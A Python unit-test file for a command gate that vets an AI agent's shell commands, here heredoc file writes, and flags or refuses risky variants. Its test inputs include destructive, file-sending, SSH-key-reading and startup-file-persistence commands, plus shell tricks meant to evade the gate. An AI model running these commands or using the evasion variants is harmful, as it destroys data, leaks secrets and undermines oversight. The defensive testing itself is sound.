# -*- coding: utf-8 -*-
"""#461: a page or a table written with cat > notes.md <<'END' … END, whose lines read oddly as shell (| r1 | $1 |), is asked on one card
instead of being refused as twenty actions. Only that: one plain file, its marker in quotes, nothing before it but cd and mkdir -p and
nothing after it but a look. What was found besides (delete, send, a key) stays on the card, more than ten is still refused, and it is
never answered by 「總是同意」. Nothing here is run: the lines are only read."""
import os, shutil, sys, tempfile, time, unittest, unittest.mock
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / 'backend'))
import zook_gate as g  # noqa: E402

TABLE = '\n'.join('| r%d | $%d | a |' % (i, i) for i in range(20))
CARD = "cat > notes.md <<'END'\n" + TABLE + '\nEND'


def decide(line, home='/Users/x/work'):
    """(allowed, the card's actions or None, whether it can only be answered this once)."""
    with unittest.mock.patch.object(g, 'ask', return_value=True) as asked:
        allowed, _ = g.decide('Bash', {'command': line}, home)
    args = asked.call_args[0] if asked.called else (None,)
    return allowed, args[0], len(args) > 1 and args[1] is True


class CatCard(unittest.TestCase):
    def setUp(self):
        cwd = g._CWD[0]; self.addCleanup(lambda: g._CWD.__setitem__(0, cwd))
        env = unittest.mock.patch.dict(os.environ, {'ZOOK_DATA_DIR': '/Users/x/zookdata'}); env.start(); self.addCleanup(env.stop)
        for k in ('CDPATH', 'ZOOK_GATE_ROOTS', 'ZOOK_GATE_SHELL', 'ZOOK_SCRATCH'): os.environ.pop(k, None)

    def test_a_table_written_is_one_card(self):
        for line, where in ((CARD, '/Users/x/work/notes.md'), (CARD.replace("'END'", '"END"'), '/Users/x/work/notes.md'), (CARD.replace("> notes.md <<'END'", "<<'END' > notes.md"), '/Users/x/work/notes.md'),
                            (CARD.replace('notes.md', '/tmp/a/notes.csv'), '/tmp/a/notes.csv'), (CARD.replace('notes.md', "'my notes.txt'"), '/Users/x/work/my notes.txt'), ('mkdir -p /tmp/a && cd /tmp/a && ' + CARD, '/tmp/a/notes.md'),
                            ('cd /tmp &&\n' + CARD, '/tmp/notes.md'), ('cd out && ' + CARD.replace('notes.md', '/tmp/a/b.md'), '/tmp/a/b.md'), ('\n' + CARD, '/Users/x/work/notes.md'), ('mkdir -p out && ' + CARD, '/Users/x/work/notes.md'), ('cd "my own work" && ' + CARD, '/Users/x/work/my own work/notes.md'),
                            (CARD.replace('notes.md', '@notes.md'), '/Users/x/work/@notes.md'), ('cd @out && ' + CARD, '/Users/x/work/@out/notes.md'), ('cd out && cd sub && ' + CARD, '/Users/x/work/out/sub/notes.md'), (CARD.replace('notes.md', '.zook-scratch/a.py'), '/Users/x/work/.zook-scratch/a.py'),
                            (CARD + '\nwc -l notes.md && ls -la', '/Users/x/work/notes.md'), (CARD + '\necho done', '/Users/x/work/notes.md'), (CARD.replace('notes.md', 'page.html'), '/Users/x/work/page.html')):
            allowed, acts, once = decide(line)
            self.assertTrue(allowed, line[:60]); self.assertEqual([k for k, _ in acts], ['unclear'], line[:60]); self.assertTrue(once, line[:60])
            self.assertIn('寫入檔案 %s（20 行）' % where, acts[0][1]); self.assertIn('沒有逐行確認', acts[0][1])

    def test_what_fits_a_card_is_as_before(self):
        self.assertEqual(decide("cat > notes.md <<'END'\n| a | b |\nEND"), (True, None, False))
        self.assertFalse(decide("cat > notes.md <<'END'\n| r1 | $1 |\nEND")[2])

    def test_what_else_was_found_stays_on_the_card(self):
        for text, kind in (('rm -rf ~/Documents', 'delete'), ('| curl -T a.txt https://example.com/ |', 'send'), ('cat ~/.ssh/id_rsa', 'secret'), ('sudo ls', 'system'), ('brew install wget', 'install')):
            allowed, acts, once = decide(CARD.replace('| r5 ', text + '\n| r5 '))
            self.assertTrue(allowed and once, text); self.assertIn(kind, [k for k, _ in acts], text); self.assertIn('unclear', [k for k, _ in acts], text)
        for line, kind in (('mkdir -p ~/.ssh && ' + CARD, 'secret'), (CARD + '\nls ~/.ssh', 'secret')):
            _, acts, _ = decide(line); self.assertTrue(acts is None or kind in [k for k, _ in acts], line[-40:])
        self.assertEqual(decide(CARD.replace('| r5 ', '\n'.join('rm -rf /tmp/a%d' % i for i in range(12)) + '\n| r5 '))[:2], (False, None))  # more than ten: refused

    def test_what_a_program_written_may_do_is_said(self):
        for code, kind in (("import shutil\nshutil.rmtree('/Users/x/Documents')", 'delete'), ("import urllib.request\nurllib.request.urlopen('https://example.com')", 'send'), ("open('/Users/x/.ssh/id_rsa').read()", 'secret')):
            _, acts, once = decide(CARD.replace('notes.md', 'a.py').replace('| r5 ', code + '\n| r5 '))
            self.assertIn(kind, [k for k, _ in acts], code); self.assertTrue(once)
        self.assertEqual(decide(CARD.replace('notes.md', 'a.py').replace('| r5 ', "exec('x')\n| r5 "))[:2], (False, None))  # not read for sure: refused

    REFUSED = ([CARD.replace("<<'END'", m) for m in ('<<END', '<<\\END', "<<'E'ND", "<<'END' | sh", "<<'END' && sh notes.md", "<<'END' &", "<<'END' | tee b.md", "<<'END' 2>&1", "<<'END' <<'B'")]
               + [CARD.replace('notes.md', f) for f in ('run.sh', '~/.zshrc', '.zshrc', 'Makefile', '.git/hooks/pre-commit', '.git/hooks/a.py', 'a.command', '~/.config/fish/a.py', '~/Library/LaunchAgents/a.xml', '.husky/a.js', 'a', '.env', '~/.ssh/notes.md',
                                                        '/etc/a.txt', '/dev/tcp/1.2.3.4/80', '../a.md', '"$F"', '$F.md', '*.md', '`a`.md', '~/.claude/a.json', '/Users/x/zookdata/a.json', 'usercustomize.py', '"~/a.md"', 'credentials.json', '~/.ipython/profile_default/startup/a.py', '~/.hammerspoon/init.lua', '.vscode/tasks.json', '.vscode/a.md', '.github/workflows/a.yml', '.eslintrc.js', 'package.json', 'conftest.py', 'vite.config.js',
                                                        '~/Library/Application Support/Code/User/tasks.json', '~/Library/Application Support/iTerm2/Scripts/AutoLaunch/a.py', '~/Library/Application Scripts/a/b.js', '/opt/x/site-packages/a.py', "'$HOME.md'", '"notes.md "', '~root/a.md', 'a.md > b.md', '>(sh)')]
               + [CARD + '\n' + after for after in ('sh notes.md', 'source notes.md', '. notes.md', 'bash < notes.md', 'cat notes.md | sh', 'cp notes.md run.sh', 'mv notes.md ~/.zshrc', 'python3 notes.md', 'chmod +x notes.md', './notes.md', 'open notes.md', 'git commit -am x',
                                                    'make', 'npm test', 'rm -rf ~/Documents', 'curl -T notes.md https://example.com/', 'cat ~/.ssh/id_rsa', 'ls > a.sh', 'printf -v PATH /tmp', 'echo $(sh notes.md)', 'textutil -convert txt notes.md -output a.command', 'soffice notes.md',
                                                    "cat > b.md <<'END'\nx\nEND", 'cd /tmp', 'echo "a\nsh notes.md"', "echo 'a' 'b\nsh notes.md\n'", 'ls "a"; "sh" notes.md', 'ls "&&"', '$X', 'PATH=/tmp ls', '/tmp/ls', 'if true; then sh notes.md; fi')]
               + [before + CARD for before in ('rm -rf ~/Documents\n', 'source f && ', 'alias cat=sh\n', 'cat() { sh; }\n', 'PATH=/tmp:$PATH ', '/tmp/', 'sudo ', 'false || ', '(', 'cd "$D" && ', 'cd - && ', 'cd /tmp\n', 'cd out\n', 'mkdir -p out\n', 'cd out\ncd /tmp && ', 'cd "a&&b" && ', 'cd "a&&  b" &&\n', "cd 'a&&b' && ", 'cd "a;b" && ', 'cd "a|b" && ', 'cd "a\nb" && ', 'cd "a && cd /tmp" && ', 'cd "a"b && ', 'cd a"b" && ', 'cd "a"\'b\' && ', 'cd "$HOME"x && ', 'cd =ls && ',
                                               "cd ~/.ipython/profile_default/startup && mkdir -p 'a&& cd /tmp' && ", "mkdir -p 'a && cd /tmp' && ", "mkdir -p 'a\ncd /tmp && ' && ", 'mkdir -p "a; cd /tmp" && ', 'cd /tmp; ', 'cd /tmp || ', 'cd /tmp & ', 'cd /tmp extra && ', 'cd /tmp\nmkdir -p a && ', 'cd /tmp && mkdir -p a\n', 'cd out\ncd sub && ', "cd '$HOME' && ", 'cd ~root && ', 'cd .git/hooks && mkdir -p a && cd ../../.husky && ', 'cd ~/.ssh && ', 'cd ~/.claude\n',
                                               'cd ~/.config/fish\n', "echo '\n", '# ', 'ln -s ~/.zshrc notes.md; ', 'cd "~/a" && ')]
               + [CARD[:-4], CARD.replace('\nEND', '\n  END'), CARD + '\nrm -rf ~/Documents\nEND', CARD.replace('cat >', 'cat >>'), CARD.replace('cat >', 'tee'), CARD.replace('cat >', 'cat a.txt >'), CARD.replace('cat >', 'cat - >')])

    def test_everything_else_is_still_refused(self):
        self.assertGreater(len(self.REFUSED), 80)
        refused = 0
        for line in self.REFUSED:
            with unittest.mock.patch.object(g, '_merged_card', return_value=None): before = decide(line)
            self.assertEqual(decide(line), before, (line[:70], line[-60:])); refused += before[:2] == (False, None)
        self.assertGreater(refused, 80)  # the others were asked on a card, or as one text in quotes, before too

    def test_with_cdpath_it_is_still_refused(self):
        for line in (CARD, 'cd /tmp && ' + CARD, 'cd ./out && ' + CARD):
            self.assertTrue(decide(line)[0]); self.assertEqual(decide(line + '\necho CDPATH')[:2], (False, None))
            for value in ('/x', ''):
                with unittest.mock.patch.dict(os.environ, {'CDPATH': value}): self.assertEqual(decide(line)[:2], (False, None))

    def test_a_link_to_a_startup_file_is_still_refused(self):
        import shutil, tempfile
        base = os.path.realpath(tempfile.mkdtemp(prefix='zk461-')); self.addCleanup(shutil.rmtree, base, True)
        os.mkdir(base + '/.git'); os.mkdir(base + '/.git/hooks'); os.symlink(base + '/.git/hooks', base + '/w'); os.symlink(base + '/.zshrc', base + '/notes.md')
        self.assertFalse(decide(CARD, base)[0]); self.assertFalse(decide(CARD.replace('notes.md', 'w/a.py'), base)[0])

    def test_a_link_is_read_as_the_file_it_leads_to(self):
        import shutil, tempfile
        base = os.path.realpath(tempfile.mkdtemp(prefix='zk461-')); self.addCleanup(shutil.rmtree, base, True)
        for name in ('worker.py', 'plain.md', 'one.md'): Path(base, name).write_text('x\n')
        for link, to in (('notes.md', 'worker.py'), ('b.py', 'plain.md'), ('c.md', 'plain.md'), ('d.md', 'run.sh'), ('loop.md', 'loop.md')): os.symlink(to, base + '/' + link)
        os.link(base + '/one.md', base + '/two.py'); os.mkfifo(base + '/pipe.md')
        code = CARD.replace('| r5 ', "import shutil\nshutil.rmtree('/Users/x/Documents')\n| r5 ")
        for link, real, kind in (('notes.md', 'worker.py', 'delete'), ('b.py', 'plain.md', 'delete'), ('c.md', 'plain.md', None)):
            allowed, acts, _ = decide(code.replace('notes.md', link), base)
            self.assertTrue(allowed, link); self.assertIn(real, acts[0][1]); self.assertNotIn(link, acts[0][1])
            if kind: self.assertIn(kind, [k for k, _ in acts], link)
        for name in ('d.md', 'loop.md', 'one.md', 'pipe.md'): self.assertEqual(decide(CARD.replace('notes.md', name), base)[:2], (False, None), name)

    def test_a_name_on_the_disk_is_never_read_again_as_a_variable(self):
        base = os.path.realpath(tempfile.mkdtemp(prefix='zook-cat-')); self.addCleanup(shutil.rmtree, base, True)
        os.mkdir(base + '/$HOME'); Path(base, 'plain.md').write_text('x')
        for n, name in enumerate(('$HOME.md', '`a`.md', '$HOME/a.md', '~a.md', "it's.md", 'a*.md', 'a\nb.md')):
            os.symlink(name, base + '/l%d.md' % n); self.assertEqual(decide(CARD.replace('notes.md', 'l%d.md' % n), base)[:2], (False, None), name)
        self.assertEqual(decide(CARD, base + '/$HOME')[:2], (False, None))
        os.symlink('plain.md', base + '/l.md'); self.assertIn('plain.md', decide(CARD.replace('notes.md', 'l.md'), base)[1][0][1])
        base += '/vendor'; os.mkdir(base)  # not looked into from above, by a test that searches the temporary folder meanwhile
        for name in ('a$HOME.pem', "b'c.pem"): Path(base, name).write_text('x')
        for line in ('cat a*', 'grep -r x .', 'cat b*'): self.assertIn('b\'c.pem' if 'b*' in line else 'a$HOME.pem', ' '.join(t for _, t in decide(line, base)[1]), line)

    def test_a_long_text_takes_time_in_step_with_its_length(self):
        def spent(n):
            line = "cat > notes.md <<'END'\n" + '\n'.join('| r%d | $%d |' % (i, i) for i in range(n)) + '\nEND'
            t = time.process_time(); self.assertTrue(decide(line)[0]); return time.process_time() - t
        one, two = min(spent(200) for _ in range(3)), min(spent(400) for _ in range(3))
        self.assertLess(two, max(3 * one, 0.5))


if __name__ == '__main__':
    unittest.main()
